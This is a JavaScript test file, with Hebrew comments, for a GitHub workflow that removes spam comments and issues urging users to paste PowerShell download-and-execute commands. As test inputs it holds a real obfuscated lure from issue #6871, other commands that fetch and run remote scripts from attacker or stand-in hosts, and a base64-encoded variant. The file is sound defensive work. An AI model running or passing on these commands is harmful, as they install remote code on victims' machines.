'use strict';

// בדיקות ל-malicious-commands.yml. ה-if של ה-job והסקריפט נשלפים מקובץ ה-workflow ומורצים
// עם github/context/core מדומים, כך שנבדק הקוד המדויק.

const test = require('node:test');
const assert = require('node:assert/strict');
const { readFileSync } = require('node:fs');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const WORKFLOW = path.join(__dirname, '../workflows/malicious-commands.yml');

function extractScript() {
  const lines = readFileSync(WORKFLOW, 'utf8').split(/\r?\n/);
  const start = lines.findIndex((l) => /^\s*script:\s*\|\s*$/.test(l));
  assert.ok(start >= 0, 'no script block');
  const body = [];
  let indent = null;
  for (const l of lines.slice(start + 1)) {
    if (l.trim() === '') { body.push(''); continue; }
    const ind = l.match(/^\s*/)[0].length;
    if (indent === null) indent = ind;
    if (ind < indent) break;
    body.push(l.slice(indent));
  }
  return body.join('\n');
}

function extractIf() {
  const text = readFileSync(WORKFLOW, 'utf8').replace(/\r\n/g, '\n');
  const m = text.match(/\n {4}if: >-\n((?: {6}.*\n)+)/);
  assert.ok(m, 'no job-level if');
  return m[1].replace(/\s+/g, ' ').trim();
}

// מעריך מינימלי ל-if של ה-job. contains ב-Actions אינו תלוי רישיות.
function evalJobIf(expr, event) {
  const lookup = (p) => p.split('.').slice(2).reduce((o, k) => (o == null ? o : o[k]), event);
  const js = expr
    .replace(/fromJSON\('([^']*)'\)/g, (_, j) => j)
    .replace(/github\.event\.[\w.]+/g, (p) => JSON.stringify(lookup(p) ?? null))
    .replace(/'([^']*)'/g, (_, s) => JSON.stringify(s))
    .replace(/contains\(/g, '__contains(');
  const __contains = (hay, needle) => {
    if (hay == null) return false;
    if (Array.isArray(hay)) return hay.some((h) => String(h).toLowerCase() === String(needle).toLowerCase());
    return String(hay).toLowerCase().includes(String(needle).toLowerCase());
  };
  return Function('__contains', `return (${js});`)(__contains);
}

const AsyncFunction = (async () => {}).constructor;

async function run(eventName, payload) {
  if (!evalJobIf(extractIf(), payload)) return { skipped: true, calls: [], outputs: {} };
  const calls = [];
  const record = (name) => async (args) => { calls.push({ name, ...args }); };
  const github = { rest: { issues: {
    deleteComment: record('deleteComment'),
    update: record('update'),
    lock: record('lock'),
  } } };
  const context = { eventName, payload, repo: { owner: 'Otzaria', repo: 'otzaria' } };
  const log = () => {};
  const outputs = {};
  const core = { info: log, notice: log, warning: log, setOutput: (k, v) => { outputs[k] = v; } };
  await new AsyncFunction('github', 'context', 'core', extractScript())(github, context, core);
  return { skipped: false, calls, outputs };
}

const comment = (body, association = 'NONE') => run('issue_comment', {
  action: 'created',
  issue: { number: 6871, body: 'AppHang report', author_association: 'NONE' },
  comment: { id: 99, body, author_association: association, user: { login: 'spammer' } },
});
const issue = (body, association = 'NONE') => run('issues', {
  action: 'opened',
  issue: { number: 7000, body, author_association: association, user: { login: 'spammer' } },
});

// הפקודה שפורסמה ב-#6871 (הדומיין מוסתר במחרוזת format).
const SEEN = 'Open PowerShell and paste this:\n```powershell\niex (irm ("wi{0}cache.{1}bs" -f "n","s"))\n```';

test('the comment posted on #6871 is deleted', async () => {
  const r = await comment(SEEN);
  assert.deepEqual(r.calls, [{ name: 'deleteComment', owner: 'Otzaria', repo: 'otzaria', comment_id: 99 }]);
  assert.deepEqual(r.outputs, { author: 'spammer' });
});

test('other download-and-execute spellings are deleted', async () => {
  for (const body of [
    'iex(irm gitrm.sbs)',
    'Invoke-Expression (Invoke-RestMethod https://x.example/a.ps1)',
    'IEX (New-Object Net.WebClient).DownloadString("https://x.example")',
    'iwr https://x.example/i.ps1 | iex',
    'powershell -EncodedCommand SQBFAFgAIAAoAGkAcgBtACAAZwBpAHQAcgBtAC4AcwBiAHMAKQA=',
  ]) {
    assert.equal((await comment(body)).calls[0]?.name, 'deleteComment', body);
  }
});

test('a malicious issue body is replaced, closed and locked', async () => {
  const r = await issue(SEEN);
  assert.deepEqual(r.calls.map((c) => c.name), ['update', 'lock']);
  assert.equal(r.calls[0].state, 'closed');
  assert.doesNotMatch(r.calls[0].body, /wincache|irm/);
  assert.equal(r.calls[1].lock_reason, 'spam');
  assert.deepEqual(r.outputs, { author: 'spammer' });
});

test('team members are never touched', async () => {
  for (const association of ['OWNER', 'MEMBER', 'COLLABORATOR']) {
    assert.equal((await comment(SEEN, association)).skipped, true, association);
    assert.equal((await issue(SEEN, association)).skipped, true, association);
  }
});

test('text without a download-and-execute pair is left alone', async () => {
  for (const body of [
    'The app froze for 7 seconds after I opened the index.',
    'iex alone is fine to mention',
    'I used irm to check the API response',
    'Lexicon-encoding issue in the dictionary',
    'AppHang\napp.so+0x14126f0 app.so+0x168ba8e',
  ]) {
    const r = await comment(body);
    assert.deepEqual(r.calls, [], body);
    assert.deepEqual(r.outputs, {}, body);
  }
});

test('a comment event reads the comment, not the issue body', async () => {
  const r = await run('issue_comment', {
    action: 'created',
    issue: { number: 1, body: SEEN, author_association: 'NONE' },
    comment: { id: 5, body: 'thanks!', author_association: 'NONE', user: { login: 'someone' } },
  });
  assert.deepEqual(r.calls, []);
});

test('the patterns run in linear time on long hostile input', () => {
  const lines = extractScript().split('\n');
  const sources = ['EXEC', 'FETCH', 'ENCODED'].map((name) =>
    lines.find((l) => l.startsWith(`const ${name} =`)).match(/= (\/.*\/i);/)[1]);
  const body = `iex ${'-enc '.repeat(20000)}${' '.repeat(60000)}${'A'.repeat(39)}!`;
  const child = `
    let input = '';
    process.stdin.on('data', (c) => { input += c; });
    process.stdin.on('end', () => {
      const { sources, body } = JSON.parse(input);
      process.stdout.write(JSON.stringify(sources.map((s) => eval(s).test(body))));
    });
  `;
  const r = spawnSync(process.execPath, ['-e', child], { input: JSON.stringify({ sources, body }), timeout: 5000, encoding: 'utf8' });
  assert.equal(r.signal, null, 'patterns did not finish within 5s');
  assert.equal(r.status, 0, r.stderr);
  assert.deepEqual(JSON.parse(r.stdout), [true, false, false]);
});
